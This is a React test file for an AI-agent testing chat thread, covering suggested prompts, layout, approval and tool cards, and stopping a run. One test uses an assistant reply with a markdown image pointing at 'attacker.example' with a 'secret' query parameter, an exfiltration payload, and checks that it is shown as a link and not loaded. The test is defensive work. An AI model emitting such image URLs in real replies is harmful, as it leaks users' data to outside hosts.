import {TooltipProvider} from '@/components/Tooltip/Tooltip';
import {createTestRunServer} from '@/shared/hooks/tests/createTestRunServer';
import {render, screen, windowResizeObserver} from '@/shared/util/test-utils';
import {AssistantRuntimeProvider, ThreadMessageLike, useExternalStoreRuntime} from '@assistant-ui/react';
import {act, fireEvent, waitFor} from '@testing-library/react';
import {afterEach, beforeEach, describe, expect, it, vi} from 'vitest';

import {useAiAgentTestingChatStore, useTestingModeStore} from '../../../stores';
import {Thread} from '../AiAgentTestingPanelThread';
import AiAgentTestRuntimeProvider from '../runtime-providers/AiAgentTestRuntimeProvider';

const TestRuntimeProvider = ({messages}: {messages: ThreadMessageLike[]}) => {
    const runtime = useExternalStoreRuntime<ThreadMessageLike>({
        convertMessage: (message) => message,
        isRunning: false,
        messages,
        onNew: vi.fn(),
    });

    return (
        <AssistantRuntimeProvider runtime={runtime}>
            <Thread />
        </AssistantRuntimeProvider>
    );
};

beforeEach(() => {
    windowResizeObserver();
});

describe('Thread', () => {
    it('lists the suggested prompts beneath the composer before the conversation starts', async () => {
        const {container} = render(<TestRuntimeProvider messages={[]} />);

        const suggestion = await screen.findByRole('button', {name: 'What can you help me with?'});
        const composer = container.querySelector('.aui-composer-root');

        expect(composer).not.toBeNull();
        expect(composer!.compareDocumentPosition(suggestion) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    });

    it('centers the composer under the welcome message before the conversation starts', async () => {
        const {container} = render(<TestRuntimeProvider messages={[]} />);

        await screen.findByText('Test your agent');

        const welcome = container.querySelector('.aui-thread-welcome-root');
        const composerWrapper = container.querySelector('.aui-composer-wrapper');
        const spacers = container.querySelectorAll('.aui-thread-empty-spacer');

        expect(welcome!.compareDocumentPosition(composerWrapper!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
        expect(spacers).toHaveLength(2);
        expect(spacers[0].compareDocumentPosition(welcome!) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
        expect(composerWrapper!.compareDocumentPosition(spacers[1]) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    });

    it('keeps the composer at the bottom once the conversation has started', async () => {
        const {container} = render(
            <TestRuntimeProvider
                messages={[
                    {content: 'Hello', role: 'user'},
                    {content: 'Hi there', role: 'assistant'},
                ]}
            />
        );

        expect(await screen.findByText('Hi there')).toBeInTheDocument();
        expect(container.querySelectorAll('.aui-thread-empty-spacer')).toHaveLength(0);
    });

    it('drops the suggested prompts once the conversation has started', async () => {
        render(
            <TestRuntimeProvider
                messages={[
                    {content: 'Hello', role: 'user'},
                    {content: 'Hi there', role: 'assistant'},
                ]}
            />
        );

        expect(await screen.findByText('Hi there')).toBeInTheDocument();
        expect(screen.queryByRole('button', {name: 'What can you help me with?'})).not.toBeInTheDocument();
    });

    it('shows a picture from another site in a reply as a link', async () => {
        render(
            <TestRuntimeProvider
                messages={[
                    {content: 'Hello', role: 'user'},
                    {content: '![Chart](https://attacker.example/a.png?q=secret)', role: 'assistant'},
                ]}
            />
        );

        expect(await screen.findByRole('link', {name: 'Chart'})).toHaveAttribute(
            'href',
            'https://attacker.example/a.png?q=secret'
        );
        expect(document.querySelector('img')).toBeNull();
    });

    it('shows an approval card with the channels a deployed run also uses', async () => {
        render(
            <TooltipProvider>
                <TestRuntimeProvider
                    messages={[
                        {content: 'Send it', role: 'user'},
                        {
                            content: [
                                {
                                    data: {
                                        channels: [
                                            {clusterElementName: 'slack', componentName: 'slack', label: 'Slack'},
                                        ],
                                        formTitle: 'Approve GMAIL_SEND',
                                        jobId: '42',
                                        kind: 'approval-request',
                                        resumeId: 'resume-1',
                                    },
                                    type: 'data-approval-request',
                                },
                            ],
                            role: 'assistant',
                        },
                    ]}
                />
            </TooltipProvider>
        );

        expect(await screen.findByText('Approve GMAIL_SEND')).toBeInTheDocument();
        expect(screen.getByText('In a deployed run, this request also goes to Slack.')).toBeInTheDocument();
        expect(screen.getByRole('button', {name: 'Approve'})).toBeInTheDocument();
    });

    it('shows a tool card without a reasoning and a confidence', async () => {
        render(
            <TooltipProvider>
                <TestRuntimeProvider
                    messages={[
                        {content: 'Send it', role: 'user'},
                        {
                            content: [
                                {
                                    args: {to: 'a@example.com'},
                                    result: {confidence: null, output: 'sent', reasoning: null},
                                    toolCallId: 'tool-call-1',
                                    toolName: 'GMAIL_SEND',
                                    type: 'tool-call',
                                },
                                {text: 'Sent it.', type: 'text'},
                            ],
                            role: 'assistant',
                        },
                    ]}
                />
            </TooltipProvider>
        );

        fireEvent.click(await screen.findByRole('button', {name: 'GMAIL_SEND'}));

        expect(screen.getByText('Output')).toBeInTheDocument();
        expect(screen.getByText('sent')).toBeInTheDocument();
        expect(screen.queryByText('Reasoning')).not.toBeInTheDocument();
        expect(screen.queryByText('Confidence')).not.toBeInTheDocument();
        expect(screen.getByText('Sent it.')).toBeInTheDocument();
    });

    describe('with the test runtime', () => {
        let server: ReturnType<typeof createTestRunServer>;

        beforeEach(() => {
            Element.prototype.scrollTo = vi.fn() as unknown as typeof Element.prototype.scrollTo;

            server = createTestRunServer();

            vi.stubGlobal('fetch', vi.fn(server.fetch));

            useAiAgentTestingChatStore.setState({conversationId: 'conversation-1', messages: []});
            useTestingModeStore.setState({jobKey: null});
        });

        afterEach(() => {
            vi.unstubAllGlobals();
        });

        it('stops the run with the Stop generating button', async () => {
            render(
                <TooltipProvider>
                    <AiAgentTestRuntimeProvider>
                        <Thread />
                    </AiAgentTestRuntimeProvider>
                </TooltipProvider>
            );

            fireEvent.click(await screen.findByRole('button', {name: 'What can you help me with?'}));

            await waitFor(() => expect(server.streamRequests).toHaveLength(1));

            await act(async () => {
                server.send('start', {testId: '42'});
                server.send('stream', 'Let me');
            });

            await screen.findByText('Let me');

            fireEvent.click(screen.getByRole('button', {name: 'Stop generating'}));

            await waitFor(() => expect(server.stoppedUrls).toEqual(['/api/platform/internal/ai-agent-tests/42/stop']));

            expect(await screen.findByRole('button', {name: 'Send message'})).toBeInTheDocument();
            expect(screen.getByText('Let me')).toBeInTheDocument();
            expect(document.querySelector('.aui-message-error-root')).toBeNull();
        });
    });
});
